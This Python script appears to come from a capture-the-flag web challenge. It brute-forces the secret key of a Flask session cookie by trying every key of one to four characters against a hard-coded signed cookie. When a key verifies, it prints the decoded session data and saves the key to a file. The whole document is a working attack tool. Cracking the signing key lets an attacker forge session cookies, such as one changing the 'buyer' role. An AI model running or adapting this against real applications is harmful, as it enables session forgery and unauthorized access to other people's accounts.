import itertools
import string
import sys
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer, BadSignature

cookie_str = "eyJyb2xlIjoiYnV5ZXIiLCJ1c2VyIjoiYl92ZG10d3AifQ.apkwIw.b3yzo3Fe3YV5J39yQ9I_4XBXlgE"

def test_key(k):
    try:
        s = URLSafeTimedSerializer(
            secret_key=k,
            salt='cookie-session',
            serializer=TaggedJSONSerializer(),
            signer_kwargs={'key_derivation': 'hmac', 'digest_method': 'sha1'}
        )
        data = s.loads(cookie_str)
        print(f"\n[+] FOUND SECRET KEY: {repr(k)} -> Data: {data}")
        with open("Test/Web/NOSJ/secret_key.txt", "w") as out:
            out.write(k)
        return True
    except BadSignature:
        return False
    except Exception:
        return False

# Brute-force 1 to 4 chars
charset = string.ascii_lowercase + string.ascii_uppercase + string.digits + "_-!"

print("[*] Brute-forcing 1-3 character keys...")
for length in range(1, 4):
    for p in itertools.product(charset, repeat=length):
        k = "".join(p)
        if test_key(k):
            sys.exit(0)

print("[*] Testing 4 character keys...")
for p in itertools.product(charset, repeat=4):
    k = "".join(p)
    if test_key(k):
        sys.exit(0)

print("[-] Finished 1-4 char brute force.")
